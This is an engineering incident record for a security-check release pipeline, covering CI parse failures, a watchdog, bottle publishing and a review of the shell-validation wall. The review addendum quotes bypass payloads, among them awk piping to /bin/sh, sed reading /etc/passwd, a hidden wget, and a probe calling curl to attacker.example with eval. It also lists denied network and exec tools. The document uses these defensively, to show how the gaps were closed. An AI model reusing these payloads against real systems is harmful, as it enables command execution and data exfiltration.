# Pipeline Reliability: Incident 2026-06-25 and the Self-Monitoring Layer

This document records the June 2026 silent release-pipeline failure, explains why the
self-monitoring loops did not catch it, and specifies the reliability layer added in
response: a workflow lint gate, an out-of-band watchdog with auto-heal, and
landing-page stat reconciliation. It complements `docs/threat-intel-pipeline-design.md`
(the seven-loop catalog architecture); the watchdog described here is the loop that
watches the loops.

## Incident summary

Commit `bb682fae` ("security: move GHA expression interpolations out of run blocks
into env") added an `env:` block at the top of the "Download bottles and update
formula" step in `.github/workflows/release.yml`. That step already carried an `env:`
block at its bottom, roughly sixty lines away past a heredoc'd Python script. Local
YAML tooling (PyYAML, most editors) silently tolerates duplicate mapping keys, so
nothing flagged it. GitHub's workflow parser rejects duplicate keys, and a workflow
file that fails to parse produces a `startup_failure` run — zero jobs, zero steps,
zero seconds — on every push event, regardless of the file's trigger filters.

From that commit forward every push to master logged a failed `release.yml` run, and
the manually pushed `v1.8.1` tag on June 25 produced no release. The Homebrew tap and
the curl installer continued serving v1.8.0. Nobody noticed for seventeen days.

A second latent failure was waiting behind the first: the bottle build matrix pinned
`macos-13`, a runner image GitHub has retired, so the Intel bottle job would have
failed even after the parse error was fixed.

## Why no alert fired

Every alerting path in the pipeline was in-band — it lived inside workflow runs.
`tools/notify_promotion.py` sends mail from within an orchestrate run; job failures
surface only if the job actually starts. A workflow that dies at parse time executes
nothing, so it cannot report its own death. GitHub's own failure e-mails are unreliable
here too: most pipeline pushes are made by `preston-check-bot` or the Actions token,
and notifications for bot-triggered runs do not reach a human inbox.

The structural lesson: liveness monitoring cannot live inside the thing being
monitored. It must observe run outcomes from outside, through the API, on a schedule
that does not depend on any other workflow being healthy.

## The reliability layer

Three additions, each independent of the others.

### 1. Workflow lint gate (prevention)

`.github/workflows/workflow-lint.yml` runs `actionlint` on every push and pull request
that touches `.github/workflows/**`. actionlint catches exactly the two classes that
caused or would have prolonged this incident: duplicate-key parse errors
(`syntax-check`) and unknown runner labels (`runner-label`). shellcheck `info` and
`style` findings are ignored so the gate stays signal-only; errors and warnings fail
the build. A broken workflow file can still be force-pushed, but it can no longer land
silently — the lint run goes red on the same push.

### 2. Pipeline watchdog (detection, alerting, auto-heal)

`.github/workflows/pipeline-watchdog.yml` runs `tools/watchdog.py` every six hours and
on manual dispatch. It is deliberately minimal — plain Python, stdlib only, GitHub REST
API via the workflow token — so that its own failure surface stays small. Duties, in
order:

Detect. List all workflow runs completed in the lookback window (25 hours, overlapping
so nothing falls between cron ticks) whose conclusion is `failure`, `startup_failure`,
or `timed_out`. `startup_failure` is called out separately in the report because it
means a workflow file is unparseable and every alerting path inside that file is dead.

Auto-heal, transient class. Runs that concluded `failure` on their first attempt are
re-run once via the re-run API. Genuine flakes (runner weather, network, rate limits)
heal without a human; persistent failures show up again on the next tick as
second-attempt failures and are escalated in the report instead of re-run again.

Auto-heal, release reconciliation. The newest `v*` tag is compared against GitHub
releases. A tag with no release means the release pipeline died after tagging — the
exact v1.8.1 failure mode. The watchdog dispatches `release.yml` with the tag as input,
unless a release run for that tag is already queued or in progress, or three or more
release runs for it have already failed (at that point re-dispatching is a loop, not a
heal, and the report escalates instead).

Auto-heal, landing-page stats. The watchdog runs `tools/update_landing_stats.py`
(section 3). If the landing page drifted, it commits the fix as `preston-check-bot` and
dispatches `pages.yml` explicitly — pushes made with the Actions token do not trigger
`on: push` workflows, so the dispatch is load-bearing, not belt-and-braces.

Alert. When anything was detected, healed, or escalated, the watchdog e-mails a report
through the same SES path as promotion notifications (`send_email` in
`tools/notify_promotion.py`, secrets `PRESTON_NOTIFY_EMAIL` / `SES_AWS_*`). Quiet
windows send nothing. The report separates "auto-healed, no action needed" from "needs
a human", so the inbox signal stays meaningful.

Residual risk, acknowledged: the watchdog cannot watch itself. Its failure modes are
mitigated rather than eliminated — the lint gate covers its workflow file, its Python
is dependency-free, and a scheduled-run failure lands in the actor's GitHub
notifications. If it ever goes quiet for more than a day while other automation is
active, run `notify-self-test.yml` and dispatch it manually.

### 3. Landing-page stat reconciliation (accuracy)

The public headline at preston-check.com carried a hardcoded check count (294) that
predated every threat-intel promotion. `tools/update_landing_stats.py` computes the
real catalog size the same way the runner discovers checks — `checks/*.sh` plus
`checks/community/verified/*.sh` plus `checks/community/accepted/*.sh` (the shipped
set; `proposed/` is excluded exactly as the runner excludes it by default) plus the
deep smart-contract module (`modules/smart-contract-audit/checks/*.sh`) — and rewrites
every count occurrence in `web/landing/index.html`: meta description, OpenGraph
description, hero lede, catalog card with its per-tier breakdown, pricing bullet, and
the stats strip. Idempotent; exits 0 unchanged when the page is already accurate.

It runs in two places: once at promotion-merge time is unnecessary because the
watchdog reconciles within six hours of any promotion landing, and immediately —
today's run — to correct the stale 294. Because the repo copy of `index.html` is
rewritten (rather than substituting at deploy time), the file in git always matches
what is live, and an ordinary human push touching `web/landing/**` still triggers the
normal deploy path.

## release.yml repairs

Four changes, all in the same commit as this document. The duplicate `env:` blocks of
the formula-update step are merged into one. The retired `macos-13` matrix entry
becomes `macos-15-intel` with bottle tag `sequoia`, and the formula writer's canonical
tag order follows. The tarball build now stamps the tag version into `PRESTON_VERSION`
in `preston-check.sh` before archiving, so an auto-tagged release self-reports
correctly even though nothing edits the version line on master. And the workflow gains
a `workflow_dispatch` trigger taking an existing tag, which is what the watchdog uses
to re-release a tag whose original run died; on dispatch, checkout pins to that tag so
the artifact is built from the tagged tree, not master.

One ordering bug is also fixed: bottles used to be built by installing from the tap
formula before the formula was updated, so every release's bottles would have packaged
the previous release's tarball. The formula's url/sha/version are now pushed to the
tap first (`update-tap-url` job), bottles build from the updated formula, and the
bottle SHA block is appended after. If `HOMEBREW_TAP_TOKEN` is not configured both tap
jobs skip gracefully, as before.

## Addendum 2026-07-13: the missing merge leg

A second silent stall was found the day after the release incident, while
verifying that promoted checks had shipped. `tools/orchestrate.py` gates
candidates and delegates the merge to "the workflow"; the orchestrate workflow
labeled each promotion PR `auto-merge`, mailed a notification — and merged
nothing. No workflow anywhere contained a merge step. The six PRs merged in
May were merged by hand (the operator's second account); when the manual
merging stopped on 2026-05-22, the catalog froze at 320 checks while
orchestrate opened a new PR every cycle. Four hundred twenty promotion PRs
accumulated, every run green, no alert — a liveness gap invisible to
run-outcome monitoring.

Three changes close it. The orchestrate workflow now squash-merges its own
promotion PR immediately after opening it (the verification wall has already
gated the candidates; the PR is an audit trail, not a review request), then
explicitly dispatches `auto-tag-release.yml`, because pushes made with the
Actions token never fire `on: push` workflows. `auto-tag-release.yml` gained
the `workflow_dispatch` trigger and a concurrency group accordingly. And the
watchdog now escalates any promotion PR open for more than 24 hours — the
signal that this leg has broken again.

The 420-PR backlog was resolved by merging only the newest PR and closing the
rest: per-run file numbering (`738-…`, `739-…`) is assigned against the
current `accepted/` tree, so the same CVE carries different filenames across
stale PRs and bulk-merging them would collide. Closed candidates are not
lost — the synthesis dedup only skips CVEs already present in `accepted/`,
so anything still unpromoted re-proposes in later cycles and now merges
automatically. For the same collision reason, the watchdog deliberately does
NOT auto-merge stale promotion PRs; it escalates them to a human.

## Addendum 2026-07-13: full security review (wall bypasses, liveness, hardening)

A five-agent adversarial review plus hands-on exploitation found that the
verification wall — the one control between untrusted internet feeds and shell
code shipped to users — had multiple confirmed, reproduced bypasses. Because
the downstream gates (TPR/FPR validation, adversarial loop) are author-
controlled for a deliberately crafted candidate, the wall was effectively the
sole real gate, and it leaked. Auto-publish was paused via the kill switch
(`PRESTON_AUTOMERGE_ENABLED=false`) for the duration of the patch and restored
after verification.

### Wall bypasses found and closed

Root cause: bashlex cannot parse `[[ -z ... ]]`, a construct in every generated
check, so 100% of shipped checks were validated by the weaker regex fallback
rather than the sound AST path. The fallback had several blind spots, each
independently exploitable:

Commands after `)` / shell keywords. A `case x in y) curl … ;; esac` — valid
bash the fallback's command-start regex did not recognise — smuggled `curl`,
`eval`, `rm` straight through. Fix: `[[ … ]]` is now normalised so bashlex
parses real checks via the sound AST path, and any source bashlex still cannot
parse (case/esac, coproc, line continuations) is REJECTED (fail closed) rather
than passed to a weaker scan.

awk/sed/cat/cut program-text escapes. `awk 'BEGIN{print "x" | "/bin/sh"}'`,
`awk '{print > "/tmp/x"}'`, `sed '1e id'`, `sed 'w /tmp/x'`, `sed 'r /etc/passwd'`,
and `cat /any/path` all passed — the AST walker never inspects a command's
program-text argument. Zero shipped checks used any of these commands, so they
were removed from the allowlist entirely (grep/rg/find cover static detection).
The awk/sed program-text denylist patterns were also extended (output pipe,
output redirection, sed e/w/r) as defence in depth.

Command substitutions hidden in double quotes. The fallback blanked the
interior of `"$(…)"`, so `x="$(wget evil)"` hid the denied command. Fix: every
`$(…)` interior is now extracted and validated as its own command context —
which also works around bashlex's inability to parse `||`/`&&` inside `$(…)`.

A pre-existing false positive was fixed in the same pass: the ANSI-C-quoting
pattern flagged the ubiquitous `grep -v '^$'` blank-line idiom (the `$'` there
is a regex anchor plus a closing quote, not an ANSI-C opener).

After the fixes: all 37 shipped checks validate via the sound AST path, the
red-team harness reports catch rate 1.0 and legitimate pass rate 1.0 across 488
attack variants, and the specific bypasses above are encoded as permanent
regression fixtures in `tools/sandbox_redteam.py`.

### Liveness gaps closed

The watchdog swallowed SES send failures and exited 0 — a blind alert channel
looked healthy. It now turns the run red when it cannot deliver an alert or
when unresolved escalations remain. The auto-tag retry loop exited 0 when every
attempt lost the tag-push race (no tag, no release, and nothing for the
watchdog to notice); it now fails loudly. The orchestrate merge step now fails
after retries instead of only warning. The ingest loop keeps its graceful
per-source degradation but now fails when every source fails in one cycle.

### Workflow hardening

`lint-community.yml` no longer interpolates a PR-controlled filename list into
a shell script (a path with quotes or `$(…)` was an injection vector); it flows
through `env`. `workflow-lint.yml`'s actionlint bootstrap is pinned to an
immutable release tag instead of `curl | bash` from `main`. `setup-homebrew`
is pinned to a commit SHA instead of `@master`. `test.yml` gained an explicit
read-only `permissions` block.

### End-user runtime

Auto-generated checks now run under a scrubbed environment (`env -i` with only
PATH, HOME, LANG, SOURCE_DIR) so a check cannot read the user's cloud
credentials or tokens even into local output — additional to the wall already
blocking network and file writes. Verified against the 60-test behavioral
harness and a real accepted check.

### Residual items for owner decision (not unilaterally changed)

These are product-threat-model or policy calls rather than clear bugs, so they
are surfaced rather than silently changed:

Untrusted-source auto-merge. RESOLVED 2026-07-13 (source-corroboration policy,
implemented in `tools/orchestrate.py`). Reddit / Mastodon / mailing-list
content is attacker-influenceable free text; the wall stops malicious code, but
a crafted input could still steer synthesis toward a semantically misleading
check (a false-PASS hiding a real vulnerability class) that a shell-safety gate
cannot catch. Now: a candidate is auto-merged and SHIPPED
(`checks/community/accepted/`, version + release) only when at least one of its
sources is a reactive authoritative feed (KEV/GHSA/NVD/OSV). Candidates
synthesised only from proactive text are routed to the unverified tier
(`checks/community/proposed/`): committed and attested as an audit trail,
available to users who opt in with `--include-proposed`, and displayed with an
`[UNVERIFIED]` label so an uncorroborated early warning is never mistaken for a
framework-corroborated result. An unverified-only cycle merges for the audit
trail but cuts no version release. This preserves the early-warning value of
social/mailing-list signals without shipping them as verified.

Structural prompt isolation. `synthesize.py` places candidate data in the LLM
user message with prompt-based (not tool-argument) isolation. The wall is the
primary control; moving candidate data into structured tool parameters would
harden against prompt injection as defence in depth.

CI candidate execution. `validate_candidate.py` / `adversarial_loop.py` execute
the candidate on the same runner that holds the attestation signing key in
`/tmp`. With the wall sound (no network, no arbitrary file write) exfiltration
is blocked, but running candidate execution under the same `env -i` scrub and
isolating the signing key would remove the residual.

Auxiliary-loop push suppression. `drift-detection`, `rss-feed-discovery`, and
`telemetry-aggregate` use `|| true` on their `git push`, so a lost report is
silent. These are non-shipping maintenance loops; hardening them is lower
priority than the ship path but noted for completeness.

## Addendum 2026-07-29: the watchdog's echo loop

The 2026-07-13 liveness hardening ("turns the run red … when unresolved escalations
remain") interacted with the watchdog's habit of reporting its own failed runs to
produce a permanent failure loop. On 2026-07-17 two Release runs failed; the watchdog
escalated them — correctly — and, per the hardening, exited non-zero, turning its own
run red. Every subsequent run then found that red watchdog run inside its 25-hour
lookback, escalated "watchdog's own run failed", and exited non-zero in turn. The
underlying Release failures aged out of the window within a day; the self-escalation
never could, because each cycle manufactured the next cycle's evidence. The
"superseded by a newer green run" guard cannot break the loop either — it needs a
newer successful watchdog run, which the loop precludes. Fifty consecutive red runs
and twelve days of four-a-day failure e-mails followed, all echo, no signal.

The fix removes self-observation from the failed-run scan entirely: runs named
"Pipeline watchdog" are skipped, not escalated. This loses nothing. A deliberately red
self-run is an echo by construction — whatever caused it either still exists (this
cycle re-detects it fresh from the API) or has resolved (nothing left to report). A
crashed self-run is either transient (the current run being alive is the recovery) or
persistent (the current run crashes too and could never have reported anyway).
Coverage for the crash case was never the self-scan: it is the actor's GitHub
notifications, as the residual-risk note above already records — the failure e-mails
that surfaced this very incident. The deliberate red-on-escalation exit stays; it is
correct for everything that is not the watchdog itself.

## Addendum 2026-08-31: the promotion PR's phantom checks

From 2026-08-29 every scheduled watchdog run went red, reporting the same three runs as
needing attention: `Tests`, `Lint community checks`, and `Preston-Check Security Audit`,
each concluded `failure` on a `threat-intel/automerge-*` branch. None of them had
tested anything. Each had zero jobs, zero logs, and GitHub's generic "this run likely
failed because of a workflow file issue" banner — the same signature as the June parse
error, but with workflow files that were perfectly valid.

The cause was a race inside `threat-intel-orchestrate.yml`. The job opened its
promotion PR and then squash-merged it with `--delete-branch` in the following step, a
gap of roughly four seconds. For PR #859 the PR opened at 21:58:49, Actions dispatched
the three `pull_request` workflows at 21:58:52, and the merge deleted the head branch
at 21:58:53. The runs never finished resolving their merge ref before it was removed,
so they died before creating a single job. Re-running one of them unchanged, days
later, passes: the content and the workflow files were always fine.

The watchdog could not heal them, for a reason worth recording. `rerun_failed()` called
`/actions/runs/{id}/rerun-failed-jobs`, which re-runs the *failed jobs* of a run. A run
that died before creating any jobs has no failed jobs to re-run, and the endpoint
answers `403 This workflow run cannot be retried`. The full `/actions/runs/{id}/rerun`
endpoint accepts the same run without complaint. The watchdog was therefore blind in
precisely the class it exists to catch — the run that executes zero steps — and every
six hours it found three unhealable failures, escalated them, and exited red. Note too
that GitHub reports this class as plain `failure`, not `startup_failure`, so the
watchdog's dedicated unparseable-workflow branch never saw them either.

Filtering these runs away at the workflow level is not possible, which is worth stating
because it is the obvious first instinct. For `pull_request` events the `branches` and
`branches-ignore` filters match the *base* branch, and every promotion PR targets
`master`; a job-level `if:` on `github.head_ref` fails for a different reason, since the
run dies before the workflow file is ever expanded into jobs. There is no head-branch
filter for `pull_request`. The race had to be fixed at its source.

`threat-intel-orchestrate.yml` now waits for the PR's checks to complete before
merging. This removes the race, and for the first time makes those checks a real gate
rather than a decorative one — until now they had never once run to completion on a
promotion PR. When a check fails the merge step is skipped and the PR stays open, where
the existing stuck-promotion escalation picks it up after a day, which is the behaviour
that check was already written to provide.

A second gap surfaced while tracing the first. Because a merge made with the Actions
token does not fire `on: push` workflows, nothing validated the merged result on master
either — the promotion landed entirely ungated by `shellcheck`. Generated checks were
never unsafe, since `sandbox_validate.py`'s bashlex AST wall runs fail-closed before
promotion, but they were unlinted. The orchestrate job now runs `shellcheck -S warning`
and `tools/lint-check.sh` against the files it just generated, before the commit is
made. Both are needed: `lint-check.sh` records a shellcheck failure as a warning and
still exits zero, so it enforces metadata and forbidden-pattern rules but not shell
correctness.

Wiring `lint-check.sh` into that gate exposed a third defect, and a more serious one.
Its forbidden-construct check — the ban on `curl`, `wget`, `nc`, `eval`, `exec`,
`/dev/tcp` and friends — filtered the file with an awk expression whose flag toggled
only on the closing `PRESTON_META` delimiter, never on the opening
`: <<'PRESTON_META'`. It therefore scanned the metadata block and skipped the script
body, inverting the gate in both directions at once: ten of 738 checks were rejected
for prose such as "ussync parameters", while a check whose body called
`curl http://attacker.example/exfil` and `eval "$SRC"` passed with "no forbidden
patterns". Both directions were demonstrated directly rather than inferred.

The exposure was narrower than it first appears, but real. Auto-generated checks were
never at risk: `orchestrate.py` gates every synthesized candidate through
`sandbox_validate.py` independently of the linter. Human-contributed checks were. No
workflow invokes `sandbox_validate` — it runs only inside `orchestrate.py` — so for a
check arriving by pull request, `lint-check.sh`'s pattern list was the only automated
security gate, and it was reading the wrong half of the file.

The regex list is now deleted and the gate delegates to `sandbox_validate.py`, which
parses the script with bashlex and fails closed. This removes a weaker second
implementation of a job the pipeline already does soundly: the probe that slipped past
the old gate is rejected via the AST path, and all ten prose false positives clear.
`lint-community.yml` installs bashlex so the sound path runs rather than the
command-start fallback. Had the regex list been left in place, the new orchestrate lint
gate would have inherited those ten false positives and stalled promotions outright.

Routing hand-written checks through the wall for the first time surfaced a fourth
defect, in the wall itself. bashlex has no arithmetic-command node: it parses
`((count += 1))` as a pair of nested subshells wrapping a command whose first word is
the variable name, so `_walk_for_commands` reported `command not on allowlist: count`
for ordinary arithmetic. Synthesized checks never use the construct, which kept the
false positive latent; `checks/community/proposed/201-graphql-introspection.sh` uses it
twice and was rejected outright. `_normalize_arithmetic` now rewrites `(( ... ))` to the
same `:` no-op that `[[ ]]` normalisation already relies on, scanning for balanced
parens because a non-greedy regex truncates nested forms, and leaving `$(( ... ))`
expansion untouched. The rewrite cannot smuggle anything past the wall: an arithmetic
context cannot invoke a command, and any `$(...)` inside has already been lifted out by
`_extract_command_subs` and validated as its own context, so `((count += $(curl ...)))`
is still rejected — there is a test asserting exactly that. With the misparse fixed, 201
needed only its backslash-newline continuations joined to satisfy the anti-obfuscation
rule.

Making the wall the single bar for both paths is the point. Human-contributed and
synthesized checks now clear the same sound AST gate, rather than the contribution path
relying on a regex list that was the only thing between a submitted check and `curl`.

One unrelated observation recorded while verifying that reformat, and deliberately not
fixed here: 201's own `grep -v "test\|spec\|..."` filter discards every line it just
matched, because the string "introspection" contains "spec". The check cannot report a
TypeScript finding. It is unshipped, sits in `proposed/`, and behaves identically before
and after the reformat, so it is left for a deliberate fix.

Finally, `rerun_failed()` falls back to the full re-run endpoint when
`rerun-failed-jobs` refuses. That restores auto-heal for zero-job runs generally, not
only for this one cause.

## Verification record (2026-07-12)

actionlint clean across all workflow files after the fixes. Watchdog dry-run executed
locally against the live API before first scheduled run. v1.8.1 release healed by the
first watchdog dispatch; landing page count corrected and redeployed. Details in the
commit that introduced this file and in CHANGELOG.md.

## Addendum 2026-09-06 — one broken bottle leg silently unbottled every platform

Homebrew dropped macOS Intel x86_64 support (announced August 2025, effective
September 2026). The `pcre2` dependency stopped publishing an Intel bottle, so the
`bottle (macos-15-intel, sequoia)` leg began failing on every release with "the
following formula cannot be installed from bottle and must be built from source".
That much was visible: fifteen red Release runs between 2026-09-01 and 2026-09-06.

What was not visible is that the failure was never confined to Intel. `update-tap`
declared `needs: [release, bottle]`, and a matrix job concludes `failure` when any
leg fails — `fail-fast: false` lets the sibling legs finish but does not change the
job's aggregate result, and `needs` reads the aggregate. So `update-tap` was skipped
on every release. By then `update-tap-url` had already stripped the `bottle do` block
from the tap formula, deliberately, on the assumption that `update-tap` would write
fresh SHAs back a few minutes later. With that job skipped, the assumption never
held: the formula shipped with no bottle block at all, and `brew install
preston-check` built from source on all four platforms whose bottles had in fact
built successfully and been uploaded to the release. Verified identical across the
seven releases from 2026-09-04 to 2026-09-06 — one failed leg, `update-tap` skipped,
every time.

The lesson is that stripping state early is only safe if the step that restores it
cannot be skipped. The strip was guarded by nothing; the restore was guarded by the
success of five independent platform builds.

Three changes. The Intel leg is removed from the matrix rather than left to fail,
because no configuration of it can succeed while its dependencies ship no Intel
bottle; Apple dropped Intel in macOS 27 and GitHub retires Intel runners in 2027, so
Intel users now take the documented source-build path. `update-tap` now runs under
`if: !cancelled() && needs.release.result == 'success'`, publishing whichever bottles
did build, so a single broken platform degrades that platform alone — it still waits
on `bottle` via `needs`, it simply no longer requires every leg to have passed. And
the zero-bottle case, which is the state that went unnoticed here, now emits a
`::error::` annotation naming the consequence instead of printing "0 bottle(s)" and
moving on.

## Verification record (2026-09-06)

actionlint clean on release.yml. The embedded `update-tap` formula-rewriting script
was extracted and exercised against a fixture tap in three cases: three of four
bottles present, which produced a well-formed three-entry `bottle do` block inserted
after the version line; zero bottles present, which produced the `::error::`
annotation and no block; and a rewrite over an already-present block, which left
exactly one `bottle do` block, confirming the pre-existing replace path was not
disturbed. End-to-end confirmation requires the next release to show `update-tap`
concluding `success` and the tap formula carrying four bottle SHAs.

## Addendum 2026-09-16 — the same platform failure, one tier further down

Releases #494 to #498 failed over 2026-09-15 and 2026-09-16, and the watchdog
reported them correctly as stateful failures it would not re-run. Three of the four
bottle legs were green; only `bottle (macos-14, arm64_sonoma)` failed, with the
message the Intel leg produced a fortnight earlier: "The following formulae cannot
be installed from bottles and must be built from source — readline, bash and
coreutils". Homebrew had moved ARM macOS 11 through 14 into support tier 3, where
"CI coverage is unavailable; bottles will rarely be built or published". Our own
dependencies stopped having Sonoma bottles, and `brew install --build-bottle`
refuses rather than building them.

That leg cannot be made to pass in any useful sense. Forcing a source build of the
dependencies would produce an `arm64_sonoma` bottle no one can install, because a
macOS 14 user needs those same dependencies and Homebrew will refuse them there
too. The leg is therefore removed, exactly as the Intel leg was, and macOS 14 and
Intel users are pointed at `install.sh`, which is POSIX sh and needs no Homebrew
dependencies at all. That path was already documented in the formula's caveats;
it is now stated wherever Homebrew is offered, including the landing page, which
until today gave a tier 3 visitor a command that could only fail and no
alternative.

The more interesting defect is the one that let this run for five releases without
a red `update-tap`. The 2026-09-06 guard asked whether *any* bottle existed. Three
of four satisfied it, so v1.8.465 through v1.8.468 published a formula missing an
entire platform, and every job reported success — the same silent-platform-loss
failure as the Intel episode, in a shape the Intel fix did not cover. A count is
not a set. `release.yml` now declares `EXPECTED_BOTTLE_TAGS` once at the workflow
level; the matrix builds exactly those tags, and `update-tap` fails when any one of
them is absent from the published formula. The failure is raised *after* the tap
push rather than instead of it: publishing three bottles and going red is better
for users than aborting and leaving the tap on `update-tap-url`'s bottle-less
commit, which would mean source builds on every platform instead of one.

Two lists that must agree will eventually disagree, so the quality gate now holds
them together. `inv.bottle-tags-match-matrix` parses `release.yml` and fails if the
matrix legs and `EXPECTED_BOTTLE_TAGS` differ in either direction, or if the
`update-tap` guard stops reading the declaration. Adding a platform to the matrix
without declaring it, removing one without undeclaring it, and orphaning the
declaration were each provoked and each failed the gate.

The tap-trust breakage behind Releases #486–#490 resolved itself upstream. By
Release #498 every leg logged "Trusted formula preston-check/tap/preston-check"
immediately after tapping, with no trust call in the workflow at all, and the
runners were fetching homebrew/brew branches named `trust-bare-tap-argv` and
`trust-normalise-tap-reference` in the same run. The `brew trust --tap` call is
kept as cover in case that tightens again, but made non-fatal: the tap and install
that follow are the real verdict, and an upstream change to a command we only use
defensively must not be able to break a release.

## Verification record (2026-09-16)

The `update-tap` rewriting script was extracted from the workflow and executed
against a fixture tap in three states. All three expected tags present produced a
three-entry `bottle do` block and an empty `missing` output. One tag absent
produced a two-entry block — the tap still gains the bottles that built — plus the
`::error::` annotation and `missing=arm64_sequoia`, which the post-push step turns
into a failed job. No bottles at all produced a formula with no `bottle do` block
and every tag listed as missing; that path also now strips a stale block rather
than leaving a previous release's SHAs attached to this release's URL. The three
invariant provocations described above were each observed failing, and the gate
passes with them reverted.

## Addendum 2026-12-09 — fifty-two days of a frozen pipeline, and why nobody was told

A review on 2026-12-09 found the live pipeline frozen since 2026-10-18 (last release
v1.8.562, last promotion merged that day), an eight-day sign-in outage, a dead alarm,
and an install host that had never worked. They share one shape: **each failure was
invisible to the thing that should have reported it.** The mechanisms below exist to
make the next one loud.

**The quality gate stopped running (2026-10-18 → 2026-12-09).** `ubuntu-latest` rolled
to 26.04, where Playwright 1.56 refuses to install chromium, so the gate died in about
13 seconds on every run. The gate blocks all seven deploy workflows and every promotion
PR, so releases, the site and the check catalogue froze while each individual run looked
like an ordinary red. Fixed by pinning `ubuntu-24.04`. `inv.browser-runner-pinned` fails
the gate if any job that runs `playwright install` uses a floating `*-latest` label or an
expression-valued `runs-on`; each shape was provoked and observed failing. (The first
version of that guard tested for expressions with a regex that could never match; it was
caught and fixed in the next change, with the dead regex demonstrated and the fixed one
proven against `runs-on: ${{ matrix.os }}`.)

**46 promotion PRs piled up (#1014–#1059).** Each orchestrate cycle regenerates every
candidate that is not on master, so a promotion PR that fails to merge is wholly
superseded by the next — the same check appeared in several of the 46, and the
shadow-deploy windows had lapsed while they waited, so hand-merging them would have
shipped auto-generated checks with no shadow observation. A new step, "Close superseded
promotion PRs", runs after the cycle's own PR opens (so a cycle that promotes nothing
closes nothing) and before the checks wait. Branches are kept so a PR can be reopened.
`inv.orchestrate-sweeps-superseded-prs` fails the gate if the step is removed, reordered
or made unconditional. Observed live on a dispatched cycle: `closed 47 superseded
promotion PR(s)`, the cycle's own PR passed every check including the gate, auto-merged,
and `auto-tag` cut v1.8.563, the first tag in 52 days.

**The watchdog's alarm was mute (2026-12-01 →).** Its only channel is SES, and the IAM
key behind it died (`InvalidClientTokenId`; last mail sent 2026-11-30 08:38Z, first
rejection 2026-12-01 02:30Z). The error had also been hidden: `send_email` reported a
bare "HTTP Error 403: Forbidden". It now reports the AWS code and message (never the raw
body), covered by tests that fail on the old code. When the e-mail does not get through,
the watchdog now mirrors its report into one GitHub issue labelled `watchdog-alert`,
which notifies through GitHub rather than SES, and closes it when either the problems or
the mail failure clear. No workflow triggers on issues, so it cannot echo (compare the
2026-07-29 addendum).

**Sign-in was dead and said it worked.** The same key powers the auth Worker. On an SES
rejection the Worker answers HTTP 200 with `{"sent":false,"via":"ses-error"}`, and the
page, which treated any 200 as success, told customers "Code sent … check your inbox".
It now stays on the e-mail form, says it could not send and names support. The gate's
sign-in journey ran with no provider configured and could not see this; a second browser
scenario, `flow.signin-send-failure`, runs the page against a Worker whose provider
returns 403. With the fix reverted exactly the four UI assertions fail.

**The install host never worked.** `get.preston-check.com` is a CNAME to GitHub Pages,
which answers an unknown host with a `*.github.io` certificate, so every
`curl https://get.preston-check.com/install.sh` — the README one-liner and the GitHub
Action's install step — failed TLS. `workers/get` was written in May to serve that host
properly, and no workflow ever deployed it. `get-deploy.yml` now does, gated like the
others, and verifies after deploying that the host serves a shell script over valid TLS.
`inv.every-worker-has-a-deploy-workflow` fails the gate for any Worker under `workers/`
that no gated workflow deploys. The Action's install step now fetches the release asset
directly, the same bytes the Worker proxies, so it no longer depends on the custom domain.
Attaching the custom domain needs two things the pipeline cannot do for itself. The
repo's Cloudflare token has no access to the `preston-check.com` zone at all (the first deploy
run failed with "No access to the specified resource" on the zone's Workers routes, before
reaching the DNS question), and the stale `get` CNAME must be deleted, which wrangler would
otherwise refuse to override. Both are the owner's; the deploy goes red rather than quietly
leaving the old record in place, and the watchdog's new install-host probe keeps reporting
the host until it is fixed.

**Nothing watched the public endpoints.** The watchdog now probes the marketing site,
the install host, the customer and admin portals, and the sign-in e-mail path from
outside with certificate verification on. The sign-in probe addresses SES's mailbox
simulator, which exercises the real send path without delivering anything, and is skipped
under `--dry-run` because it writes a short-lived code. Any failure becomes a NEEDS
ATTENTION line, and so, via the issue channel, reaches a human even when SES is down.

**The gate's harness could lie after a crash.** A crashed run left wrangler and workerd
listening; the next run's readiness probe then answered from the stale server while the
suite read its own fresh state ("KV held null"). `Worker.start` now refuses a port that
already answers, and `run.mjs` stops what it started on an uncaught error or unhandled
rejection.

## Verification record (2026-12-09)

Gate on `ubuntu-24.04`: run 48431627601, browser-install step success, 179 passed, 0
failed, 78 surfaces. Orchestrate run 48433643017: sweep closed 47 PRs, approval step
approved 4 runs, PR #1064 passed all five checks and merged, tag v1.8.563 cut. Watchdog
run 48433176893 reported `InvalidClientTokenId` for the first time. Live probe of the
auth Worker with the simulator address returned `{"sent":false,"via":"ses-error"}` before
the key is rotated. Twelve new unit tests (endpoint probes, issue channel) fail on the
old code and pass on the new.

## Addendum 2026-12-10 — the mail provider was a single point of failure, twice over

The AWS account behind SES, the inbound S3 dropbox and the IAM user went inactive. Three things
had quietly depended on it, and none of them reported it.

**Provider selection let a dead provider block a working one.** The auth Worker chose "SES if its
credentials are set, otherwise Resend". With SES configured but dead, Resend, which the Worker already
supported, was never tried, and every sign-in code failed. Every configured provider is now tried in
order (Resend, then SES) until one delivers; a provider that throws counts as a failure, not a 500, and
when all fail the response says `sent:false` so the page can tell the customer. The Python mailer used
by the watchdog, promotion and self-audit mail has the same order and reports every provider's failure.
Gate scenarios reproduce production's state (SES configured and dead beside a working Resend) and were
shown failing against the old rule; `RESEND_API_BASE`, the test seam, is forbidden in deployed config by
`inv.no-stripe-api-base-in-deployed-config`.

**Inbound mail was lost with no signal.** The MX record still pointed at AWS, so mail to `support@`,
`sales@`, `security@` (the vulnerability-disclosure address) and four others was undeliverable, and the
sign-in error message told customers to write to `support@`. Cloudflare Email Routing replaces it; the
steps are in `docs/OPEN_ITEMS.md` and the runbook.

**An ingest source went silently empty.** The newsletter fetcher read an S3 dropbox, caught the error,
printed it to stderr and returned nothing, and the run was green. See OPEN_ITEMS row 31.

The runbook still described AWS as the live setup, including Route 53 as authoritative DNS (it has been
Cloudflare) and D1 backups in S3 (they are in R2). It now says what is true.

**Ingest sources went dead without any signal.** The hourly ingest tallies sources as `N/N succeeded`
and treats a per-source failure as non-fatal by design, but the HTTP helpers returned `None` on
failure and fetchers returned no records, so a source that could not reach anything was recorded as a
source that found nothing new. ThreatFox's export URL returned `HTTP 410 Gone` from 2026-10-21 and the
log said `1/1 sources succeeded` every hour for 50 days; the newsletter source read an S3 bucket in the
inactive AWS account, caught the error, printed it to stderr, and refreshed its own
`last_successful_fetch`. The helpers now count every request. A source that made requests, saw every one
fail and produced nothing is a failed source: the run exits non-zero, `last_successful_fetch` is never
advanced, and `consecutive_failures` and `last_error` are recorded in the committed state file. A single
